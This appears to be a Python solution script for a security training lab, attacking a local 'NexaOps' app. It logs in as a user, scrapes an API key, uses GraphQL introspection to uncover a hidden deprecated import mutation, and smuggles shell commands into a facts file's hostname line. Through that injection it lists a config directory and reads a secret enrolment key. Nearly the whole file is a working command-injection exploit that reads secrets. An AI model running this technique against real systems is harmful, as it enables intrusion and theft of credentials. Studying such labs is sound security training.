#!/usr/bin/env python3
"""Lab 59 solution: a deprecated facts import.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and copies the API key from My account, finds the deprecated importer that default
introspection hides, uploads facts files through the Automation API whose hostname= line carries a command, and
imports them with the deprecated mutation, which runs the host name through /bin/sh. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser and copy the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def call(method: str, url: str, key: str, body: bytes | None = None, content_type: str | None = None):
    request = urllib.request.Request(url, data=body, method=method, headers={"Authorization": f"Bearer {key}"})
    if content_type:
        request.add_header("Content-Type", content_type)
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()


def graphql(base: str, key: str, query: str, variables: dict | None = None) -> dict:
    body = json.dumps({"query": query, "variables": variables or {}}).encode()
    status, raw = call("POST", f"{base}/graphql", key, body, "application/json")
    if status != 200:
        fail(f"/graphql answered {status}: {raw.decode(errors='replace')}")
    return json.loads(raw)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    key = api_key(base, "marcus.chen")
    print("[+] API key of marcus.chen copied from My account")

    # 1. The way in: default introspection hides deprecated fields; includeDeprecated shows them.
    fields = graphql(base, key, '{ __type(name: "Mutation") { fields(includeDeprecated: true) '
                                '{ name isDeprecated deprecationReason } } }')["data"]["__type"]["fields"]
    legacy = next((f["name"] for f in fields if f["isDeprecated"] and "Facts" in f["name"]), None)
    if legacy is None:
        fail("no deprecated facts importer in the schema")
    reason = next(f["deprecationReason"] for f in fields if f["name"] == legacy)
    print(f"[+] deprecated mutation {legacy}: {reason}")

    def run(command: str) -> list[str]:
        # 2. Store the facts file (Automation API), 3. import it with the deprecated mutation (ops console GraphQL).
        facts = f"hostname=127.0.0.1;{command}\nrole=web\nsite=FRA1\n".encode()
        status, raw = call("POST", f"{base}/api/v2/facts/uploads", key, facts, "text/plain")
        if status != 201:
            fail(f"upload refused ({status}): {raw.decode(errors='replace')}")
        upload_id = json.loads(raw)["uploadId"]
        result = graphql(base, key, "mutation($u: ID!) { %s(uploadId: $u) { hostname output } }" % legacy,
                         {"u": upload_id})
        if result.get("errors"):
            fail(f"{legacy} refused {upload_id}: {result['errors'][0]['message']}")
        return result["data"][legacy]["output"]

    # The ping output comes first; the file names are the lines without spaces.
    listing = [line.strip() for line in run("ls conf") if re.fullmatch(r"[\w.-]+", line.strip())]
    print(f"[+] conf holds: {' '.join(listing)}")
    key_file = next((name for name in listing if name.endswith(".key")), None)
    if key_file is None:
        fail("no key file in conf")
    output = [line.strip() for line in run(f"cat conf/{key_file}")]
    secret = next((line for line in output if re.fullmatch(r"fek-[0-9a-f]{24}", line)), None)
    if secret is None:
        fail(f"the key was not in the import output: {output}")
    print(f"[+] fleet enrolment key: {secret}")


if __name__ == "__main__":
    main()
